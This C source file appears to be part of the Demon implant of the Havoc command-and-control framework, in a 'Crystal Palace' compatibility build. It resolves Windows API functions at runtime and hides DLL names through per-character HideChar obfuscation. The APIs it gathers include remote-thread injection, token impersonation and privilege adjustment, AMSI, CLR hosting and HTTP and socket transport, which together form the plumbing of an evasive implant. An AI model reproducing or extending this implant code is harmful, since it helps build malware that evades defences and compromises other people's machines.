#include <Demon.h>

#ifdef DEMON_CRYSTAL_PALACE_COMPAT

#include <core/CrystalPalace.h>
#include <core/MiniStd.h>
#include <core/Runtime.h>

#define GPA( mod, field, export_name ) \
    Instance->Win32.field = ( PVOID ) Instance->Win32.GetProcAddress( ( mod ), ( export_name ) )

VOID DemonResolveKernel32CrystalPalace( VOID )
{
    HMODULE K32 = Instance->Modules.Kernel32;

    Instance->Win32.GetProcAddress = LdrFunctionAddr( K32, H_FUNC_GETPROCADDRESS );

    GPA( K32, LoadLibraryW, "LoadLibraryW" );
    GPA( K32, VirtualProtectEx, "VirtualProtectEx" );
    GPA( K32, VirtualProtect, "VirtualProtect" );
    GPA( K32, LocalAlloc, "LocalAlloc" );
    GPA( K32, LocalReAlloc, "LocalReAlloc" );
    GPA( K32, LocalFree, "LocalFree" );
    GPA( K32, CreateRemoteThread, "CreateRemoteThread" );
    GPA( K32, CreateToolhelp32Snapshot, "CreateToolhelp32Snapshot" );
    GPA( K32, Process32FirstW, "Process32FirstW" );
    GPA( K32, Process32NextW, "Process32NextW" );
    GPA( K32, CreatePipe, "CreatePipe" );
    GPA( K32, CreateProcessW, "CreateProcessW" );
    GPA( K32, GetFullPathNameW, "GetFullPathNameW" );
    GPA( K32, CreateFileW, "CreateFileW" );
    GPA( K32, GetFileSize, "GetFileSize" );
    GPA( K32, GetFileSizeEx, "GetFileSizeEx" );
    GPA( K32, CreateNamedPipeW, "CreateNamedPipeW" );
    GPA( K32, ConvertFiberToThread, "ConvertFiberToThread" );
    GPA( K32, CreateFiberEx, "CreateFiberEx" );
    GPA( K32, ReadFile, "ReadFile" );
    GPA( K32, VirtualAllocEx, "VirtualAllocEx" );
    GPA( K32, WaitForSingleObjectEx, "WaitForSingleObjectEx" );
    GPA( K32, GetComputerNameExA, "GetComputerNameExA" );
    GPA( K32, GetExitCodeProcess, "GetExitCodeProcess" );
    GPA( K32, GetExitCodeThread, "GetExitCodeThread" );
    GPA( K32, TerminateProcess, "TerminateProcess" );
    GPA( K32, ConvertThreadToFiberEx, "ConvertThreadToFiberEx" );
    GPA( K32, SwitchToFiber, "SwitchToFiber" );
    GPA( K32, DeleteFiber, "DeleteFiber" );
    GPA( K32, AllocConsole, "AllocConsole" );
    GPA( K32, FreeConsole, "FreeConsole" );
    GPA( K32, GetConsoleWindow, "GetConsoleWindow" );
    GPA( K32, GetStdHandle, "GetStdHandle" );
    GPA( K32, SetStdHandle, "SetStdHandle" );
    GPA( K32, WaitNamedPipeW, "WaitNamedPipeW" );
    GPA( K32, PeekNamedPipe, "PeekNamedPipe" );
    GPA( K32, DisconnectNamedPipe, "DisconnectNamedPipe" );
    GPA( K32, WriteFile, "WriteFile" );
    GPA( K32, ConnectNamedPipe, "ConnectNamedPipe" );
    GPA( K32, FreeLibrary, "FreeLibrary" );
    GPA( K32, GetCurrentDirectoryW, "GetCurrentDirectoryW" );
    GPA( K32, GetFileAttributesW, "GetFileAttributesW" );
    GPA( K32, FindFirstFileW, "FindFirstFileW" );
    GPA( K32, FindNextFileW, "FindNextFileW" );
    GPA( K32, FindClose, "FindClose" );
    GPA( K32, FileTimeToSystemTime, "FileTimeToSystemTime" );
    GPA( K32, SystemTimeToTzSpecificLocalTime, "SystemTimeToTzSpecificLocalTime" );
    GPA( K32, RemoveDirectoryW, "RemoveDirectoryW" );
    GPA( K32, DeleteFileW, "DeleteFileW" );
    GPA( K32, CreateDirectoryW, "CreateDirectoryW" );
    GPA( K32, CopyFileW, "CopyFileW" );
    GPA( K32, MoveFileExW, "MoveFileExW" );
    GPA( K32, SetCurrentDirectoryW, "SetCurrentDirectoryW" );
    GPA( K32, Wow64DisableWow64FsRedirection, "Wow64DisableWow64FsRedirection" );
    GPA( K32, Wow64RevertWow64FsRedirection, "Wow64RevertWow64FsRedirection" );
    GPA( K32, GetModuleHandleA, "GetModuleHandleA" );
    GPA( K32, GetSystemTimeAsFileTime, "GetSystemTimeAsFileTime" );
    GPA( K32, GetLocalTime, "GetLocalTime" );
    GPA( K32, DuplicateHandle, "DuplicateHandle" );
    GPA( K32, AttachConsole, "AttachConsole" );
    GPA( K32, WriteConsoleA, "WriteConsoleA" );
    GPA( K32, GlobalFree, "GlobalFree" );
}

BOOL RtAdvapi32CrystalPalace( VOID )
{
    CHAR ModuleName[ 13 ] = { 0 };

    ModuleName[ 0  ] = HideChar('A');
    ModuleName[ 2  ] = HideChar('V');
    ModuleName[ 11 ] = HideChar('L');
    ModuleName[ 10 ] = HideChar('L');
    ModuleName[ 3  ] = HideChar('A');
    ModuleName[ 8  ] = HideChar('.');
    ModuleName[ 12 ] = HideChar('\0');
    ModuleName[ 6  ] = HideChar('3');
    ModuleName[ 7  ] = HideChar('2');
    ModuleName[ 1  ] = HideChar('D');
    ModuleName[ 9  ] = HideChar('D');
    ModuleName[ 5  ] = HideChar('I');
    ModuleName[ 4  ] = HideChar('P');

    if ( ( Instance->Modules.Advapi32 = LdrModuleLoad( ModuleName ) ) ) {
        HMODULE M = Instance->Modules.Advapi32;
        MemZero( ModuleName, sizeof( ModuleName ) );
        GPA( M, GetTokenInformation, "GetTokenInformation" );
        GPA( M, CreateProcessWithTokenW, "CreateProcessWithTokenW" );
        GPA( M, CreateProcessWithLogonW, "CreateProcessWithLogonW" );
        GPA( M, RevertToSelf, "RevertToSelf" );
        GPA( M, GetUserNameA, "GetUserNameA" );
        GPA( M, LogonUserW, "LogonUserW" );
        GPA( M, LookupPrivilegeValueA, "LookupPrivilegeValueA" );
        GPA( M, LookupAccountSidA, "LookupAccountSidA" );
        GPA( M, LookupAccountSidW, "LookupAccountSidW" );
        GPA( M, OpenThreadToken, "OpenThreadToken" );
        GPA( M, OpenProcessToken, "OpenProcessToken" );
        GPA( M, AdjustTokenPrivileges, "AdjustTokenPrivileges" );
        GPA( M, LookupPrivilegeNameA, "LookupPrivilegeNameA" );
        GPA( M, SystemFunction032, "SystemFunction032" );
        GPA( M, FreeSid, "FreeSid" );
        GPA( M, SetSecurityDescriptorSacl, "SetSecurityDescriptorSacl" );
        GPA( M, SetSecurityDescriptorDacl, "SetSecurityDescriptorDacl" );
        GPA( M, InitializeSecurityDescriptor, "InitializeSecurityDescriptor" );
        GPA( M, AddMandatoryAce, "AddMandatoryAce" );
        GPA( M, InitializeAcl, "InitializeAcl" );
        GPA( M, AllocateAndInitializeSid, "AllocateAndInitializeSid" );
        GPA( M, CheckTokenMembership, "CheckTokenMembership" );
        GPA( M, SetEntriesInAclW, "SetEntriesInAclW" );
        GPA( M, SetThreadToken, "SetThreadToken" );
        GPA( M, LsaNtStatusToWinError, "LsaNtStatusToWinError" );
        GPA( M, EqualSid, "EqualSid" );
        GPA( M, ConvertSidToStringSidW, "ConvertSidToStringSidW" );
        GPA( M, GetSidSubAuthorityCount, "GetSidSubAuthorityCount" );
        GPA( M, GetSidSubAuthority, "GetSidSubAuthority" );
        PUTS( "Loaded Advapi32 functions (Crystal Palace)" );
        return TRUE;
    }

    MemZero( ModuleName, sizeof( ModuleName ) );
    PUTS( "Failed to load Advapi32" );
    return FALSE;
}

BOOL RtMscoreeCrystalPalace( VOID )
{
    CHAR ModuleName[ 12 ] = { 0 };

    if ( Instance->Win32.CLRCreateInstance )
        return TRUE;

    ModuleName[ 0  ] = HideChar('M');
    ModuleName[ 1  ] = HideChar('S');
    ModuleName[ 2  ] = HideChar('C');
    ModuleName[ 3  ] = HideChar('O');
    ModuleName[ 4  ] = HideChar('R');
    ModuleName[ 5  ] = HideChar('E');
    ModuleName[ 6  ] = HideChar('E');
    ModuleName[ 7  ] = HideChar('.');
    ModuleName[ 8  ] = HideChar('D');
    ModuleName[ 9  ] = HideChar('L');
    ModuleName[ 10 ] = HideChar('L');
    ModuleName[ 11 ] = HideChar(0);

    if ( ( Instance->Modules.Mscoree = LdrModuleLoad( ModuleName ) ) ) {
        HMODULE M = Instance->Modules.Mscoree;
        MemZero( ModuleName, sizeof( ModuleName ) );
        GPA( M, CLRCreateInstance, "CLRCreateInstance" );
        PUTS( "Loaded Mscoree functions (Crystal Palace)" );
        return TRUE;
    }

    MemZero( ModuleName, sizeof( ModuleName ) );
    PUTS( "Failed to load Mscoree" );
    return FALSE;
}

BOOL RtOleaut32CrystalPalace( VOID )
{
    CHAR ModuleName[ 13 ] = { 0 };

    ModuleName[ 0  ] = HideChar('O');
    ModuleName[ 1  ] = HideChar('L');
    ModuleName[ 2  ] = HideChar('E');
    ModuleName[ 3  ] = HideChar('A');
    ModuleName[ 4  ] = HideChar('U');
    ModuleName[ 5  ] = HideChar('T');
    ModuleName[ 6  ] = HideChar('3');
    ModuleName[ 7  ] = HideChar('2');
    ModuleName[ 8  ] = HideChar('.');
    ModuleName[ 9  ] = HideChar('D');
    ModuleName[ 10 ] = HideChar('L');
    ModuleName[ 11 ] = HideChar('L');
    ModuleName[ 12 ] = HideChar(0);

    if ( ( Instance->Modules.Oleaut32 = LdrModuleLoad( ModuleName ) ) ) {
        HMODULE M = Instance->Modules.Oleaut32;
        MemZero( ModuleName, sizeof( ModuleName ) );
        GPA( M, SafeArrayAccessData, "SafeArrayAccessData" );
        GPA( M, SafeArrayUnaccessData, "SafeArrayUnaccessData" );
        GPA( M, SafeArrayCreate, "SafeArrayCreate" );
        GPA( M, SafeArrayPutElement, "SafeArrayPutElement" );
        GPA( M, SafeArrayCreateVector, "SafeArrayCreateVector" );
        GPA( M, SafeArrayDestroy, "SafeArrayDestroy" );
        GPA( M, SysAllocString, "SysAllocString" );
        PUTS( "Loaded Oleaut32 functions (Crystal Palace)" );
        return TRUE;
    }

    MemZero( ModuleName, sizeof( ModuleName ) );
    PUTS( "Failed to load Oleaut32" );
    return FALSE;
}

BOOL RtWs2_32CrystalPalace( VOID )
{
    CHAR ModuleName[ 11 ] = { 0 };

    ModuleName[ 0  ] = HideChar('W');
    ModuleName[ 1  ] = HideChar('S');
    ModuleName[ 2  ] = HideChar('2');
    ModuleName[ 3  ] = HideChar('_');
    ModuleName[ 4  ] = HideChar('3');
    ModuleName[ 5  ] = HideChar('2');
    ModuleName[ 6  ] = HideChar('.');
    ModuleName[ 7  ] = HideChar('D');
    ModuleName[ 8  ] = HideChar('L');
    ModuleName[ 9  ] = HideChar('L');
    ModuleName[ 10 ] = HideChar(0);

    if ( ( Instance->Modules.Ws2_32 = LdrModuleLoad( ModuleName ) ) ) {
        HMODULE M = Instance->Modules.Ws2_32;
        MemZero( ModuleName, sizeof( ModuleName ) );
        GPA( M, WSAStartup, "WSAStartup" );
        GPA( M, WSACleanup, "WSACleanup" );
        GPA( M, WSASocketA, "WSASocketA" );
        GPA( M, WSAGetLastError, "WSAGetLastError" );
        GPA( M, ioctlsocket, "ioctlsocket" );
        GPA( M, bind, "bind" );
        GPA( M, listen, "listen" );
        GPA( M, accept, "accept" );
        GPA( M, closesocket, "closesocket" );
        GPA( M, recv, "recv" );
        GPA( M, send, "send" );
        GPA( M, connect, "connect" );
        GPA( M, getaddrinfo, "getaddrinfo" );
        GPA( M, freeaddrinfo, "freeaddrinfo" );
        PUTS( "Loaded Ws2_32 functions (Crystal Palace)" );
        return TRUE;
    }

    MemZero( ModuleName, sizeof( ModuleName ) );
    PUTS( "Failed to load Ws2_32" );
    return FALSE;
}

BOOL RtAmsiCrystalPalace( VOID )
{
    CHAR ModuleName[ 9 ] = { 0 };

    ModuleName[ 0 ] = HideChar('A');
    ModuleName[ 1 ] = HideChar('M');
    ModuleName[ 2 ] = HideChar('S');
    ModuleName[ 3 ] = HideChar('I');
    ModuleName[ 4 ] = HideChar('.');
    ModuleName[ 5 ] = HideChar('D');
    ModuleName[ 6 ] = HideChar('L');
    ModuleName[ 7 ] = HideChar('L');
    ModuleName[ 8 ] = HideChar(0);

    if ( ( Instance->Modules.Amsi = LdrModuleLoad( ModuleName ) ) ) {
        HMODULE M = Instance->Modules.Amsi;
        MemZero( ModuleName, sizeof( ModuleName ) );
        GPA( M, AmsiScanBuffer, "AmsiScanBuffer" );
        PUTS( "Loaded Amsi functions (Crystal Palace)" );
        return TRUE;
    }

    MemZero( ModuleName, sizeof( ModuleName ) );
    PUTS( "Failed to load Amsi" );
    return FALSE;
}

#ifdef TRANSPORT_HTTP
BOOL RtWinHttpCrystalPalace( VOID )
{
    CHAR ModuleName[ 12 ] = { 0 };

    ModuleName[ 0  ] = HideChar('W');
    ModuleName[ 1  ] = HideChar('I');
    ModuleName[ 2  ] = HideChar('N');
    ModuleName[ 3  ] = HideChar('H');
    ModuleName[ 4  ] = HideChar('T');
    ModuleName[ 5  ] = HideChar('T');
    ModuleName[ 6  ] = HideChar('P');
    ModuleName[ 7  ] = HideChar('.');
    ModuleName[ 8  ] = HideChar('D');
    ModuleName[ 9  ] = HideChar('L');
    ModuleName[ 10 ] = HideChar('L');
    ModuleName[ 11 ] = HideChar(0);

    if ( ( Instance->Modules.WinHttp = LdrModuleLoad( ModuleName ) ) ) {
        HMODULE M = Instance->Modules.WinHttp;
        MemZero( ModuleName, sizeof( ModuleName ) );
        GPA( M, WinHttpOpen, "WinHttpOpen" );
        GPA( M, WinHttpConnect, "WinHttpConnect" );
        GPA( M, WinHttpOpenRequest, "WinHttpOpenRequest" );
        GPA( M, WinHttpSetOption, "WinHttpSetOption" );
        GPA( M, WinHttpCloseHandle, "WinHttpCloseHandle" );
        GPA( M, WinHttpSendRequest, "WinHttpSendRequest" );
        GPA( M, WinHttpAddRequestHeaders, "WinHttpAddRequestHeaders" );
        GPA( M, WinHttpReceiveResponse, "WinHttpReceiveResponse" );
        GPA( M, WinHttpReadData, "WinHttpReadData" );
        GPA( M, WinHttpQueryHeaders, "WinHttpQueryHeaders" );
        GPA( M, WinHttpGetIEProxyConfigForCurrentUser, "WinHttpGetIEProxyConfigForCurrentUser" );
        GPA( M, WinHttpGetProxyForUrl, "WinHttpGetProxyForUrl" );
        PUTS( "Loaded WinHttp functions (Crystal Palace)" );
        return TRUE;
    }

    MemZero( ModuleName, sizeof( ModuleName ) );
    PUTS( "Failed to load WinHttp" );
    return FALSE;
}
#endif

#endif /* DEMON_CRYSTAL_PALACE_COMPAT */